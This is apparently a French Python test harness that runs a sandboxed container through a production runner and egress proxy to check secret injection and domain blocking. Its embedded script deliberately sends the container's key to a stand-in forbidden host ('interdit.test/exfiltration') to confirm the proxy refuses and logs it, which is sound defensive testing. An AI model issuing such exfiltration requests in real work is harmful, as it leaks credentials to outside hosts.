"""L'agent simulé passe par le vrai runner et le vrai proxy de sortie (session 24).

`AgentEnBacASable` enveloppe l'agent `simule` : au démarrage d'une passe, il exécute d'abord
un conteneur de passe (image `cadence-passe-python`) par le `Runner` de production, derrière
le proxy de sortie de production (mitmproxy et ses règles), avec les quotas, le réseau
interne de la passe et un secret injecté par le proxy. Le conteneur :

- appelle le domaine autorisé de la passe avec la valeur factice de sa clé : le proxy pose
  la vraie valeur, que le serveur d'écho renvoie ;
- tente un domaine interdit : refusé et journalisé par le proxy.

Puis l'agent simulé fait la passe sur le faux dépôt. Comme un vrai adaptateur, le démarrage
est idempotent par `passe_id` : un rappel après la reprise du worker ne relance aucun
conteneur. L'issue de chaque exécution est gardée pour les vérifications du scénario.
"""

import contextlib
import json
import tempfile
import uuid
from collections.abc import Callable, Iterator
from dataclasses import dataclass
from datetime import timedelta
from decimal import Decimal
from pathlib import Path

import docker
from pydantic import SecretStr

from aides.bac_a_sable import DOSSIER_IMAGES, Banc, image, ouvrir_banc
from cadence.adaptateurs.interface import (
    AdaptateurAgent,
    EtatPasse,
    OrdreDePasse,
    PoigneePasse,
    ResultatPasse,
)
from cadence.adaptateurs.simule import AdaptateurSimule
from cadence.bac_a_sable.runner import (
    PREFIXE_FACTICE,
    Limites,
    OrdreExecution,
    ResultatExecution,
    Runner,
    SecretInjecte,
)

IMAGE = "cadence-passe-python:test"
DOMAINE = "autorise.test"
VRAI_SECRET = "Bearer vrai-jeton-de-depot-" + uuid.uuid4().hex
"""Valeur réelle (factice, propre à l'essai) que seul le proxy connaît."""
LIMITES = Limites(cpus=1, memoire_mo=256, disque_mo=64, duree=timedelta(seconds=60))

SCRIPT = """
import json, os, urllib.request, urllib.error

def requete(url, entetes=None):
    try:
        demande = urllib.request.Request(url, headers=entetes or {})
        reponse = urllib.request.urlopen(demande, timeout=10)
        return {"statut": reponse.status, "corps": json.loads(reponse.read())}
    except urllib.error.HTTPError as e:
        return {"statut": e.code}
    except Exception as e:
        return {"erreur": str(e)}

cle = os.environ["CLE_DEPOT"]
resultat = {
    "cle": cle,
    "autorise": requete("https://autorise.test/passe", {"Authorization": "Bearer " + cle}),
    "interdit": requete("https://interdit.test/exfiltration?cle=" + cle),
}
print("RESULTAT " + json.dumps(resultat), flush=True)
"""


@dataclass(frozen=True)
class Execution:
    """Issue du conteneur d'une passe, vue par le runner."""

    resultat: ResultatExecution

    def valeurs(self) -> dict[str, object]:
        for ligne in self.resultat.journaux.splitlines():
            if ligne.startswith("RESULTAT "):
                valeurs: dict[str, object] = json.loads(ligne.removeprefix("RESULTAT "))
                return valeurs
        raise AssertionError(f"aucun résultat dans la sortie :\n{self.resultat.journaux}")

    def verifier(self) -> None:
        """Domaine autorisé joint avec la vraie clé posée par le proxy ; la vraie valeur
        n'apparaît jamais dans le conteneur ; domaine interdit refusé et journalisé."""
        resultat = self.resultat
        assert resultat.code_sortie == 0, resultat.journaux
        assert not resultat.delai_depasse and not resultat.memoire_depassee
        valeurs = self.valeurs()
        assert str(valeurs["cle"]).startswith(PREFIXE_FACTICE)
        autorise = valeurs["autorise"]
        assert isinstance(autorise, dict) and autorise["statut"] == 200, autorise
        assert dict(autorise["corps"]["entetes"])["Authorization"] == VRAI_SECRET
        assert VRAI_SECRET not in resultat.journaux.replace(json.dumps(autorise), "")
        interdit = valeurs["interdit"]
        assert "403" in str(interdit), interdit
        refus = {(r.hote, r.raison) for r in resultat.requetes_refusees}
        assert ("interdit.test", "domaine non autorisé pour la passe") in refus, refus
        assert all(r.passe_id == resultat.passe_id for r in resultat.requetes_refusees)


class AgentEnBacASable:
    """`AdaptateurAgent` : conteneur de passe par le runner, puis l'agent simulé."""

    nom = AdaptateurSimule.nom

    def __init__(self, simule: AdaptateurSimule, runner: Runner, banc: Banc) -> None:
        self.simule = simule
        self.capacites = simule.capacites
        self.runner = runner
        self.banc = banc
        self.executions: dict[uuid.UUID, Execution] = {}
        self.lancements_conteneur = 0

    async def demarrer(self, ordre: OrdreDePasse) -> PoigneePasse:
        if ordre.passe_id not in self.executions:
            self.lancements_conteneur += 1
            resultat = await self.runner.executer(
                OrdreExecution(
                    passe_id=ordre.passe_id,
                    image=IMAGE,
                    commande=("python", "-c", SCRIPT),
                    domaines=(DOMAINE,),
                    secrets=(
                        SecretInjecte(
                            DOMAINE, "Authorization", SecretStr(VRAI_SECRET), "CLE_DEPOT"
                        ),
                    ),
                    limites=LIMITES,
                )
            )
            self.executions[ordre.passe_id] = Execution(resultat)
        return await self.simule.demarrer(ordre)

    async def etat(self, poignee: PoigneePasse) -> EtatPasse:
        return await self.simule.etat(poignee)

    async def annuler(self, poignee: PoigneePasse) -> None:
        await self.simule.annuler(poignee)

    async def resultat(self, poignee: PoigneePasse) -> ResultatPasse:
        return await self.simule.resultat(poignee)

    async def cout_courant(self, poignee: PoigneePasse) -> Decimal:
        return await self.simule.cout_courant(poignee)

    def ressources_restantes(self) -> list[str]:
        """Conteneurs et réseaux de passe encore présents sur le démon."""
        filtre = f"{self.banc.prefixe}-passe-"
        client = self.banc.client
        restes = [c.name or "" for c in client.containers.list(all=True, filters={"name": filtre})]
        restes += [r.name or "" for r in client.networks.list(names=[filtre])]
        return restes


@contextlib.contextmanager
def bac_a_sable() -> Iterator[Callable[[AdaptateurSimule], AdaptateurAgent]]:
    """Banc du bac à sable (Docker réel, serveur d'écho, image de passe construite depuis
    `infra/images/passe-python` si elle manque) ; rend l'enveloppe de l'agent simulé."""
    client = docker.from_env()
    client.ping()
    image(client, IMAGE, DOSSIER_IMAGES / "passe-python")
    with (
        tempfile.TemporaryDirectory(prefix="cadence-e2e-") as dossier,
        ouvrir_banc(client, Path(dossier)) as banc,
    ):

        def habiller(simule: AdaptateurSimule) -> AdaptateurAgent:
            return AgentEnBacASable(simule, banc.runner(passes_simultanees_max=4), banc)

        yield habiller
